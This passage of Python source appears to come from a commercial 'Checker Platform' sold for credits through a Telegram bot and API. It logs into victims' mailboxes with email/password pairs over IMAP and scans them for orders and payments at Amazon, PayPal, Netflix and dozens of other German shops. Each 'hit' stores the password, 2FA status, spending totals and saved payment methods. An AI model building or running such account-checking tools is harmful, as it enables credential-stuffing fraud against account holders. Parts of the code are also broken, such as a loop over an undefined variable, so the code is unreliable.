            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_wolt_order(subj, sender): continue
            found = True; orders += 1
            body, pdfs = get_body_and_pdfs(msg)
            full = subj + " " + body
            pm = _find_payment_from_body(full)
            if pm != "keine Angabe": pays.add(pm)
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "payments": sorted(pays) if pays else ["keine Angabe"]}, None

def find_amount_generic(text):
    return _find_amount_from_body(text)

def is_amazon_order(subject, sender):
    if not any(d in sender for d in AMAZON_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["bestellung", "bestellbest", "order", "versand", "versendet", "lieferung", "rechnung"])

def check_amazon(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:amazon.de OR from:amazon.com"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "amazon.de")', '(FROM "amazon.com")', '(FROM "no-reply@amazon.de")']))
    orders, found, total_sum, latest_subj = 0, False, 0.0, ""
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_amazon_order(subj, sender): continue
            found = True; orders += 1
            if not latest_subj: latest_subj = subj[:80]
            body, pdfs = get_body_and_pdfs(msg)
            full = subj + " " + body
            v = _find_amount_from_body(full)
            if v: total_sum += v
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "total_eur": round(total_sum, 2), "latest_subject": latest_subj}, None

def is_otto_order(subject, sender):
    if not any(d in sender for d in OTTO_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["bestellung", "bestellbest", "auftrag", "versand", "lieferung", "rechnung"])

def check_otto(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:otto.de OR from:aboutyou.de"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "otto.de")', '(FROM "aboutyou.de")', '(FROM "info@service.otto.de")']))
    orders, found, total_sum, latest_subj = 0, False, 0.0, ""
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_otto_order(subj, sender): continue
            found = True; orders += 1
            if not latest_subj: latest_subj = subj[:80]
            body, pdfs = get_body_and_pdfs(msg)
            full = subj + " " + body
            v = _find_amount_from_body(full)
            if v: total_sum += v
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "total_eur": round(total_sum, 2), "latest_subject": latest_subj}, None

def is_paypal_mail(subject, sender):
    if not any(d in sender for d in PAYPAL_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["zahlung", "transaktion", "payment", "receipt", "transaction", "beleg"])

def check_paypal(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:paypal.de OR from:paypal.com"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "service@paypal.de")', '(FROM "service@paypal.com")']))
    tx_count, found, total_sum, latest_subj = 0, False, 0.0, ""
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_paypal_mail(subj, sender): continue
            found = True; tx_count += 1
            if not latest_subj: latest_subj = subj[:80]
            body, pdfs = get_body_and_pdfs(msg)
            v = _find_amount_from_body(subj + " " + body)
            if v: total_sum += v
        except Exception: continue
    if not found or tx_count == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "tx_count": tx_count,
            "total_eur": round(total_sum, 2), "latest_subject": latest_subj}, None

def is_netflix_mail(subject, sender):
    if not any(d in sender for d in NETFLIX_TARGETS): return False
    s = (subject or "").lower()
    return any(k in s for k in ["zahlung", "payment", "rechnung", "invoice", "abo", "plan"])

def find_netflix_plan(text):
    if not text: return ""
    t = re.sub(r"<[^>]+>", " ", text); t = re.sub(r"\s+", " ", t).lower()
    if "premium" in t: return "Premium"
    if "standard" in t: return "Standard"
    if "basis" in t or "basic" in t: return "Basis"
    return ""

def check_netflix(imap, e, p, has_2fa, stop_cb):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e): uids = sorted_uids(gmail_search(imap, "from:netflix.com"))
    else: uids = sorted_uids(search_uids(imap, ['(FROM "info@netflix.com")', '(FROM "noreply@netflix.com")']))
    invoices, found, plan, latest_subj = 0, False, "", ""
    for uid in uids:
        if stop_cb(): break
        try:
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            if not is_netflix_mail(subj, sender): continue
            found = True; invoices += 1
            if not latest_subj: latest_subj = subj[:80]
            body, _ = get_body_and_pdfs(msg)
            pl = find_netflix_plan(subj + " " + body)
            if pl and not plan: plan = pl
        except Exception: continue
    if not found or invoices == 0: return None, "NO_TARGET"
    return {"email": e, "password": p, "has_2fa": has_2fa, "invoices": invoices,
            "plan": plan or "?", "latest_subject": latest_subj}, None

def check_douglas(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, DOUGLAS_TARGETS, ["douglas","bestellung"], "douglas")

def check_psn(imap, e, p, h, cb): return check_gaming(imap, e, p, h, cb, PSN_TARGETS, "psn")

def check_uber(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, UBER_TARGETS, ["ride","fahrt","trip","receipt"], "uber")

def check_emmy(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, EMMY_TARGETS, ["fahrt","rechnung","abo","emmy"], "emmy")

# ===================== NEUE CHECKERS (v19) =====================
def _find_amount_from_body(body, subject=""):
    if not body and not subject: return None
    t = (subject or "") + " " + (body or "")
    t = t.replace("&nbsp;", " ").replace("&euro;", "EUR").replace("\u00a0", " ")
    t = re.sub(r"<[^>]+>", " ", t); t = re.sub(r"\s+", " ", t)
    for p in [
        r"(?:Gesamt(?:summe|betrag)?|Summe|Total|Bestellwert|Betrag|Zu zahlen|Endbetrag|Rechnungsbetrag)[:\s]*(?:EUR)?\s*([0-9]{1,5}[.,][0-9]{2})",
        r"([0-9]{1,5}[.,][0-9]{2})\s*(?:EUR|€)",
    ]:
        m = re.search(p, t, re.I)
        if m:
            try:
                raw = m.group(1)
                v = float(raw.replace(".", "").replace(",", ".") if ("," in raw and raw.count(",") == 1 and "." in raw) else raw.replace(",", "."))
                if 0 < v < 100000: return round(v, 2)
            except ValueError: pass
    return None

def _find_payment_from_body(body):
    if not body: return "keine Angabe"
    t = re.sub(r"<[^>]+>", " ", body); t = re.sub(r"\s+", " ", t).lower()
    if re.search(r"\bpaypal\b", t): return "PayPal"
    if re.search(r"\bapple ?pay\b", t): return "Apple Pay"
    if re.search(r"\bgoogle ?pay\b", t): return "Google Pay"
    if re.search(r"\bklarna\b", t): return "Klarna"
    if re.search(r"\bsofort(?:überweisung)?\b", t): return "Sofort"
    if re.search(r"\bsepa\b", t): return "SEPA"
    if re.search(r"\blastschrift\b", t): return "Lastschrift"
    if re.search(r"\b(kreditkarte|credit ?card|visa|mastercard|amex|american express)\b", t): return "Kreditkarte"
    if re.search(r"\b(rechnung|invoice|auf rechnung|pay later)\b", t): return "Rechnung"
    if re.search(r"\b(bar|cash|barzahlung|bargeld)\b", t): return "Bar"
    if re.search(r"\b(gutschein|voucher|coupon)\b", t): return "Gutschein"
    if re.search(r"\b(banküberweisung|überweisung|wire transfer|bank transfer)\b", t): return "Überweisung"
    if re.search(r"\b(giropay)\b", t): return "Giropay"
    if re.search(r"\b(eps|ideal|bancontact)\b", t): return "Direkt"
    return "keine Angabe"

def _is_order_mail(subject, body, sender, extra_keywords=None):
    s = ((subject or "") + " " + (body or "")).lower()
    base = ["bestell", "order", "kauf", "purchase", "buchung", "booking",
            "versand", "versendet", "lieferung", "delivery", "rechnung",
            "invoice", "beleg", "receipt", "zahlung", "payment",
            "transaktion", "transaction", "auftrag", "confirmation",
            "bestätigung", "shipped", "delivered"]
    if extra_keywords: base.extend(extra_keywords)
    return any(k in s for k in base)

def _generic_order_check(imap, e, p, has_2fa, stop_cb, targets, extra_kw=None, mode_name=""):
    st, _ = imap.select("inbox")
    if st != "OK": return None, "SELECT_FAIL"
    if is_gmail(e):
        doms = " OR ".join(f"from:{d}" for d in targets if "." in d and "@" not in d)
        uids = sorted_uids(gmail_search(imap, doms)) if doms else []
    else:
        uids = sorted_uids(search_uids(imap, [f'(FROM "{d}")' for d in targets]))
    orders, pays, found, total, latest = 0, set(), False, 0.0, ""
    pay_stored_count = 0
    pay_not_stored_count = 0
    pay_stored_method = None
    for folder, uid in folder_uids:
        if stop_cb(): break
        try:
            try:
                imap.select(folder, readonly=True)
            except Exception:
                continue
            typ, md = imap.uid("fetch", uid, "(RFC822)")
            if typ != "OK" or not md or not isinstance(md[0], tuple): continue
            msg = email.message_from_bytes(md[0][1])
            sender, _ = get_sender_and_name(msg)
            subj = decode_str(msg.get("Subject", ""))
            body, pdfs = get_body_and_pdfs(msg)
            if not any(d.lower() in sender for d in targets): continue
            if not _is_order_mail(subj, body, sender, extra_kw): continue
            if not is_real_order(subj, body, mode_name): continue
            found = True; orders += 1
            if not latest: latest = subj[:80]
            full = subj + " " + body
            for pdf in pdfs:
                if PDF_OK:
                    try:
                        r = PdfReader(io.BytesIO(pdf))
                        for pg in r.pages[:3]: full += " " + (pg.extract_text() or "")
                    except Exception: pass
            amt = _find_amount_from_body(full)
            if amt: total += amt
            pm = _find_payment_from_body(full)
            if pm != "keine Angabe": pays.add(pm)
            try:
                ps = detect_payment_status(full)
                if ps.get("method") and ps["method"] not in pays:
                    pays.add(ps["method"])
                if ps.get("stored") is True:
                    pay_stored_count += 1
                    if not pay_stored_method:
                        pay_stored_method = ps.get("method") or pm
                elif ps.get("stored") is False:
                    pay_not_stored_count += 1
            except Exception: pass
        except Exception: continue
    if not found or orders == 0: return None, "NO_TARGET"
    _paystat = "unbekannt"
    if pay_stored_count > 0 and pay_not_stored_count == 0:
        _paystat = "gespeichert"
    elif pay_not_stored_count > 0 and pay_stored_count == 0:
        _paystat = "nicht gespeichert"
    elif pay_stored_count > 0 and pay_not_stored_count > 0:
        _paystat = "gemischt"
    return {"email": e, "password": p, "has_2fa": has_2fa, "orders_count": orders,
            "total_eur": round(total, 2),
            "payments": sorted(pays) if pays else ["keine Angabe"],
            "latest_subject": latest,
            "payment_status": _paystat,
            "payment_method": pay_stored_method or (sorted(pays)[0] if pays else None),
            "payment_stored_count": pay_stored_count,
            "payment_not_stored_count": pay_not_stored_count}, None

# --- Einzelne Checker für die 27 neuen Modes ---
def check_picnic(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, PICNIC_TARGETS, ["picnic","supermarkt"], "picnic")
def check_flaschenpost(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, FLASCHENPOST_TARGETS, ["flasche","getränk"], "flaschenpost")
def check_thalia(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, THALIA_TARGETS, ["buch","bücher","thalia"], "thalia")
def check_lotto24(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, LOTTO24_TARGETS, ["lotto","tipp","spiel"], "lotto24")
def check_temu(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, TEMU_TARGETS, ["temu","order"], "temu")
def check_airbnb(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, AIRBNB_TARGETS, ["reserv","buchung","trip","stay"], "airbnb")
def check_eventim(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, EVENTIM_TARGETS, ["ticket","event","karten"], "eventim")
def check_tiktok_shop(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, TIKTOK_SHOP_TARGETS, ["tiktok","shop"], "tiktok_shop")
def check_shein(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, SHEIN_TARGETS, ["shein","order"], "shein")
def check_mcdonalds(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, MCDONALDS_TARGETS, ["mcdonald","bestellung"], "mcdonalds")
def check_aliexpress(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, ALIEXPRESS_TARGETS, ["aliexpress","order"], "aliexpress")
def check_snapchat(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, SNAPCHAT_TARGETS, ["snapchat","login","code"], "snapchat")
def check_fashionette(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, FASHIONETTE_TARGETS, ["fashionette","bestellung"], "fashionette")
def check_garena(imap, e, p, h, cb): return check_gaming(imap, e, p, h, cb, GARENA_TARGETS, "garena")
def check_pubg(imap, e, p, h, cb): return check_gaming(imap, e, p, h, cb, PUBG_TARGETS, "pubg")
def check_lime(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, LIME_TARGETS, ["ride","fahrt","lime"], "lime")
def check_check24(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, CHECK24_TARGETS, ["check24","vergleich","konto"], "check24")
def check_sixt(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, SIXT_TARGETS, ["sixt","miete","rental"], "sixt")
def check_miles(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, MILES_TARGETS, ["miles","fahrt","rechnung"], "miles")
def check_freenow(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, FREENOW_TARGETS, ["freenow","fahrt","ride"], "freenow")
def check_takeaway(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, TAKEAWAY_TARGETS, ["takeaway","order"], "takeaway")
def check_deliveroo(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, DELIVEROO_TARGETS, ["deliveroo","order","bestellung"], "deliveroo")
def check_cooltra(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, COOLTRA_TARGETS, ["cooltra","fahrt","ride","miete"], "cooltra")
def check_booking(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, BOOKING_TARGETS, ["booking","reservierung","hotel"], "booking")
def check_bahnbonus(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, BAHNBONUS_TARGETS, ["bahn","bonus","punkte","reise"], "bahnbonus")
def check_hm(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, HM_TARGETS, ["h&m","bestellung","order"], "hm")
def check_lidl(imap, e, p, h, cb): return _generic_order_check(imap, e, p, h, cb, LIDL_TARGETS, ["lidl","bestellung","order"], "lidl")

def check_peek_cloppenburg(imap, e, p, h, cb):
    return _generic_order_check(
        imap, e, p, h, cb,
        PEEK_CLOPPENBURG_TARGETS,
        ["peek", "cloppenburg", "p&c", "bestellung", "order", "auftrag", "versand", "rechnung"],
        "peek_cloppenburg"
    )


# ===================== API KEYS (v20) =====================

def _hash_api_key(raw_key):
    return hashlib.sha256(raw_key.encode("utf-8")).hexdigest()

def generate_api_key():
    return "chk_" + secrets.token_hex(32)

def create_api_key(user_id, label="", rate_limit_per_min=60):
    raw = generate_api_key()
    key_hash = _hash_api_key(raw)
    prefix = raw[:12]
    now = datetime.utcnow().isoformat()
    with db() as c:
        cur = c.execute("""INSERT INTO api_keys
            (user_id, key_hash, key_prefix, label, rate_limit_per_min, enabled, created_at)
            VALUES(?,?,?,?,?,1,?)""",
            (user_id, key_hash, prefix, label, rate_limit_per_min, now))
        return {"id": cur.lastrowid, "raw": raw, "prefix": prefix, "label": label,
                "rate_limit_per_min": rate_limit_per_min}

def list_api_keys(user_id):
    with db() as c:
        rows = c.execute("""SELECT id, key_prefix, label, rate_limit_per_min, enabled,
                                   last_used, total_calls, created_at
                            FROM api_keys WHERE user_id=? ORDER BY id DESC""",
                         (user_id,)).fetchall()
        return [dict(r) for r in rows]

def revoke_api_key(user_id, key_id):
    with db() as c:
        cur = c.execute("UPDATE api_keys SET enabled=0 WHERE id=? AND user_id=?", (key_id, user_id))
        return cur.rowcount > 0

def delete_api_key(user_id, key_id):
    with db() as c:
        cur = c.execute("DELETE FROM api_keys WHERE id=? AND user_id=?", (key_id, user_id))
        return cur.rowcount > 0

def verify_api_key(raw_key):
    if not raw_key:
        return None, None
    kh = _hash_api_key(raw_key)
    with db() as c:
        r = c.execute("SELECT * FROM api_keys WHERE key_hash=? AND enabled=1", (kh,)).fetchone()
        if not r:
            return None, None
        key = dict(r)
        u = c.execute("SELECT * FROM users WHERE id=?", (key["user_id"],)).fetchone()
        if not u:
            return None, None
        user = dict(u)
        c.execute("UPDATE api_keys SET last_used=?, total_calls=total_calls+1 WHERE id=?",
                  (datetime.utcnow().isoformat(), key["id"]))
        return user, key

def log_api_call(key_id, user_id, endpoint, method, ip, status):
    try:
        with db() as c:
            c.execute("""INSERT INTO api_log(key_id,user_id,endpoint,method,ip,status,created_at)
                         VALUES(?,?,?,?,?,?,?)""",
                      (key_id, user_id, endpoint, method, ip or "", status,
                       datetime.utcnow().isoformat()))
    except Exception:
        pass

_API_RATE_LOCK = threading.Lock()
_API_RATE = {}

def check_rate_limit(key_id, limit_per_min):
    now = time.time()
    window = 60.0
    with _API_RATE_LOCK:
        ts = _API_RATE.get(key_id, [])
        ts = [t for t in ts if now - t < window]
        if len(ts) >= limit_per_min:
            _API_RATE[key_id] = ts
            return False
        ts.append(now)
        _API_RATE[key_id] = ts
        return True

def api_auth_required(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        auth = request.headers.get("Authorization", "")
        if not auth.startswith("Bearer "):
            log_api_call(None, None, request.path, request.method, request.remote_addr, 401)
            return jsonify({"ok": False, "error": "Missing bearer token"}), 401
        raw = auth[7:].strip()
        user, key = verify_api_key(raw)
        if not user:
            log_api_call(None, None, request.path, request.method, request.remote_addr, 401)
            return jsonify({"ok": False, "error": "Invalid API key"}), 401
        if user.get("banned"):
            log_api_call(key["id"], user["id"], request.path, request.method, request.remote_addr, 403)
            return jsonify({"ok": False, "error": "User banned"}), 403
        if not check_rate_limit(key["id"], key["rate_limit_per_min"]):
            log_api_call(key["id"], user["id"], request.path, request.method, request.remote_addr, 429)
            return jsonify({"ok": False, "error": "Rate limit exceeded"}), 429
        request._api_user = user
        request._api_key = key
        return f(*args, **kwargs)
    return wrapper


# ===================== TELEGRAM BOT v2 (Buttons + Owner) =====================

# Bot-Keyboard Helper
def _kb(rows):
    return {"inline_keyboard": rows}

def _btn(text, data):
    return {"text": text, "callback_data": data}

def _btn_url(text, url):
    return {"text": text, "url": url}

def tg_send_message_kb(token, chat_id, text, keyboard=None, parse_mode="HTML"):
    api = tg_api_for(token)
    if not api:
        return {"ok": False}
    try:
        payload = {"chat_id": chat_id, "text": text, "parse_mode": parse_mode,
                   "disable_web_page_preview": True}
        if keyboard:
            payload["reply_markup"] = keyboard
        data = json.dumps(payload).encode("utf-8")
        req = urllib.request.Request(api + "/sendMessage", data=data,
                                      headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        return {"ok": False, "description": str(e)}

def tg_edit_message(token, chat_id, msg_id, text, keyboard=None, parse_mode="HTML"):
    api = tg_api_for(token)
    if not api:
        return {"ok": False}
    try:
        payload = {"chat_id": chat_id, "message_id": msg_id, "text": text, "parse_mode": parse_mode}
        if keyboard:
            payload["reply_markup"] = keyboard
        data = json.dumps(payload).encode("utf-8")
        req = urllib.request.Request(api + "/editMessageText", data=data,
                                      headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        return {"ok": False, "description": str(e)}

def tg_answer_callback(token, cb_id, text=""):
    api = tg_api_for(token)
    if not api:
        return
    try:
        data = json.dumps({"callback_query_id": cb_id, "text": text}).encode("utf-8")
        req = urllib.request.Request(api + "/answerCallbackQuery", data=data,
                                      headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10).read()
    except Exception:
        pass

def is_owner(user):
    try:
        return int(user.get("tg_id") or 0) == OWNER_TG_ID
    except Exception:
        return False

# --- Hauptmenü ---
def bot_main_menu(user):
    name = user.get("display_name") or user.get("username") or "User"
    bal = int(float(user.get("balance") or 0))
    hits = user.get("total_hits") or 0
    text = (f"🎛 <b>Checker Platform</b>\n\n"
            f"👋 Willkommen, <b>{name}</b>\n"
            f"💰 Credits: <b>{bal:,}</b>\n"
            f"🎯 Hits: <b>{hits:,}</b>\n\n"
            f"Wähle eine Option:")
    rows = [
        [_btn("▷ Check starten", "menu:check"),
         _btn("☰ Meine Jobs", "menu:jobs")],
        [_btn("◆ Meine Hits", "menu:hits"),
         _btn("✦ Credits", "menu:credits")],
        [_btn("∞ Abo", "menu:sub"),
         _btn("🛒 Shop", "menu:shop")],
        [_btn("⚙ Einstellungen", "menu:settings"),
         _btn("? Hilfe", "menu:help")],
    ]
    if is_owner(user):
        rows.append([_btn("👑 Owner-Menü", "owner:menu")])
    return text, _kb(rows)

# --- Owner-Menü ---
def bot_owner_menu():
    text = ("👑 <b>Owner-Menü</b>\n\n"
            "Du bist der Besitzer. Wähle:")
    rows = [
        [_btn("◉ User verwalten", "owner:users"),
         _btn("▣ Alle Jobs", "owner:jobs")],
        [_btn("📊 Global Stats", "owner:stats"),
         _btn("📢 Broadcast", "owner:broadcast")],
        [_btn("💸 Credits geben", "owner:give"),
         _btn("🚫 Ban-Manager", "owner:banmgr")],
        [_btn("🛒 Shop-Rabatte", "owner:discounts"),
         _btn("⚙ System-Info", "owner:sysinfo")],
        [_btn("← Hauptmenü", "menu:main")],
    ]
    return text, _kb(rows)

# --- Kommandos / Callbacks ---
def bot_handle_command_v2(token, chat_id, user, text, msg_id=None):
    text = (text or "").strip()
    if text.startswith("/"):
        cmd = text.split()[0].lower().split("@")[0]
        args = text.split()[1:]

        if cmd in ("/start", "/menu"):
            t, k = bot_main_menu(user)
            return ("send", t, k)

        if cmd == "/help":
            t = ("<b>Verfügbare Befehle:</b>\n\n"
                 "/start oder /menu — Hauptmenü\n"
                 "/balance — Credits\n"
                 "/jobs — letzte Jobs\n"
                 "/hits — letzte Hits\n"
                 "/stats — eigene Statistiken\n"
                 "/modes — alle Checker-Modes\n"
                 "/sub — Abo-Status\n"
                 "/buy — Shop\n"
                 "/stop &lt;id&gt; — Job stoppen\n")
            if is_owner(user):
                t += "\n👑 <b>Owner:</b>\n/admin — Owner-Menü\n/broadcast — Nachricht an alle\n/globalstats — Plattform-Stats\n"
            return ("send", t, None)

        if cmd == "/balance":
            bal = int(float(user.get("balance") or 0))
            return ("send", f"💰 <b>Guthaben:</b> {bal:,} Credits", None)

        if cmd == "/jobs":
            jobs = get_user_jobs(user["id"], 10)
            if not jobs:
                return ("send", "📭 Du hast noch keine Jobs.", None)
            lines = ["☰ <b>Deine letzten Jobs:</b>\n"]
            rows = []
            for j in jobs[:8]:
                st = j.get("status", "?")
                icon = {"running": "🟦", "done": "✅", "stopped": "⏹"}.get(st, "❔")
                lines.append(f"{icon} <b>#{j['id']}</b> · {j['mode']} · {j['hits']} hits ({j['checked']}/{j['total']})")
                rows.append([_btn(f"#{j['id']} · {j['mode']}", f"job:view:{j['id']}")])
            rows.append([_btn("← Hauptmenü", "menu:main")])
            return ("send", "\n".join(lines), _kb(rows))

        if cmd == "/hits":
            hits = get_user_hits(user["id"], 10)
            if not hits:
                return ("send", "📭 Keine Hits.", None)
            lines = ["🎯 <b>Deine letzten Hits:</b>\n"]
            for h in hits[:10]:
                alive = h.get("alive", -1)
                tag = "" if alive == -1 else (" ✅" if alive else " ❌")
                lines.append(f"• <code>{h['email']}</code>\n  {h['mode']}{tag}")
            return ("send", "\n".join(lines), _kb([[ _btn("← Hauptmenü", "menu:main") ]]))

        if cmd == "/stats":
            with db() as c:
                jobs_total = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=?", (user["id"],)).fetchone()["c"]
                hits_total = c.execute("SELECT COUNT(*) c FROM hits WHERE user_id=?", (user["id"],)).fetchone()["c"]
                jobs_running = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=? AND status='running'", (user["id"],)).fetchone()["c"]
            t = (f"📊 <b>Deine Statistiken</b>\n\n"
                 f"☰ Jobs gesamt: <b>{jobs_total}</b>\n"
                 f"▷ Aktiv laufend: <b>{jobs_running}</b>\n"
                 f"🎯 Hits gesamt: <b>{hits_total}</b>\n"
                 f"💰 Credits: <b>{int(float(user.get('balance') or 0)):,}</b>\n")
            return ("send", t, _kb([[ _btn("← Hauptmenü", "menu:main") ]]))

        if cmd == "/modes":
            cats = {
                "💰 Finanzen": ["paypal", "check24"],
                "🛍 Shopping": ["amazon", "otto", "zalando", "zalando_lounge", "temu", "shein", "aliexpress", "tiktok_shop", "hm", "fashionette", "lidl", "thalia", "peek_cloppenburg"],
                "🍔 Food": ["lieferando", "wolt", "rewe", "picnic", "flaschenpost", "mcdonalds", "takeaway", "deliveroo"],
                "🎁 Bonus": ["payback", "lotto24"],
                "🎬 Digital": ["netflix", "psn", "snapchat", "garena", "pubg"],
                "🏨 Reisen": ["airbnb", "booking", "eventim"],
                "🚗 Mobility": ["emmy", "uber", "lime", "sixt", "miles", "freenow", "cooltra"],
                "🚆 Bahn": ["bahnbonus"],
                "💄 Beauty": ["douglas"],
            }
            lines = ["📋 <b>Alle Checker-Modes</b>\n"]
            for cat, modes in cats.items():
                lines.append(f"\n<b>{cat}</b>")
                for m in modes:
                    lines.append(f"• <code>{m}</code>")
            return ("send", "\n".join(lines), None)

        if cmd == "/sub":
            sub = get_user_subscription(user["id"])
            if not sub:
                return ("send", "📭 Kein aktives Abo.\n\nShop → Abos im Dashboard.", None)
            try:
                exp = datetime.fromisoformat(sub["expires_at"])
                days = max(0, (exp - datetime.utcnow()).days)
            except Exception:
                days = 0
            t = (f"∞ <b>Abo #{sub['id']}</b>\n\n"
                 f"Plan: <b>{sub['plan_id']}</b>\n"
                 f"Credits/Monat: {sub['credits_per_month']:,}\n"
                 f"Läuft bis: {sub['expires_at'][:10]} ({days}d)\n"
                 f"Auto-Renew: {'✅' if sub.get('auto_renew') else '❌'}")
            return ("send", t, None)

        if cmd == "/buy":
            return ("send", "🛒 Shop: Dashboard → Shop öffnen", None)

        if cmd == "/stop":
            if not args:
                return ("send", "❌ Nutzung: /stop &lt;job-id&gt;", None)
            try:
                jid = int(args[0])
            except Exception:
                return ("send", "❌ Ungültige ID", None)
            j = get_job(jid)
            if not j or j["user_id"] != user["id"]:
                return ("send", f"❌ Job #{jid} nicht gefunden", None)
            set_job_stop(jid)
            return ("send", f"⏹ Job #{jid} gestoppt.", None)

        # ==== OWNER-BEFEHLE ====
        if cmd == "/admin" and is_owner(user):
            t, k = bot_owner_menu()
            return ("send", t, k)

        if cmd == "/globalstats" and is_owner(user):
            s = platform_stats()
            t = (f"📊 <b>Plattform-Statistiken</b>\n\n"
                 f"👥 User: <b>{s['users']}</b> · online: <b>{s['users_online']}</b>\n"
                 f"☰ Jobs: <b>{s['jobs']}</b> · laufend: <b>{s['jobs_running']}</b> · fertig: <b>{s['jobs_done']}</b>\n"
                 f"🎯 Hits total: <b>{s['hits']}</b> · heute: <b>{s['hits_today']}</b>\n"
                 f"💰 Credits im Umlauf: <b>{s['total_balance']:,}</b>\n"
                 f"🛒 Shop: pending <b>{s['shop_pending']}</b> · bezahlt <b>{s['shop_paid']}</b>")
            return ("send", t, _kb([[ _btn("← Owner-Menü", "owner:menu") ]]))

        if cmd == "/broadcast" and is_owner(user):
            msg = " ".join(args).strip()
            if not msg:
                return ("send", "❌ Nutzung: /broadcast &lt;nachricht&gt;", None)
            with db() as c:
                users = [dict(r) for r in c.execute("SELECT tg_id FROM users WHERE banned=0").fetchall()]
            sent = 0
            for u in users:
                try:
                    r = tg_send_message(token, u["tg_id"], f"📢 <b>Nachricht vom Owner:</b>\n\n{msg}")
                    if r and r.get("ok"):
                        sent += 1
                except Exception:
                    pass
            return ("send", f"✅ Broadcast an {sent}/{len(users)} User gesendet.", None)

        if cmd == "/users" and is_owner(user):
            return ("send", "👥 Nutze das Owner-Menü → User verwalten", _kb([[ _btn("◉ User verwalten", "owner:users") ], [ _btn("← Owner-Menü", "owner:menu") ]]))

        if cmd == "/give" and is_owner(user):
            if len(args) < 2:
                return ("send", "❌ Nutzung: /give &lt;tg_id&gt; &lt;amount&gt;", None)
            try:
                target_tg = int(args[0])
                amt = float(args[1])
            except Exception:
                return ("send", "❌ Ungültige Werte", None)
            target = get_user_by_tg(target_tg)
            if not target:
                return ("send", "❌ User nicht gefunden", None)
            nb = adjust_balance(target["id"], amt, "admin_gift", "via bot", user["id"])
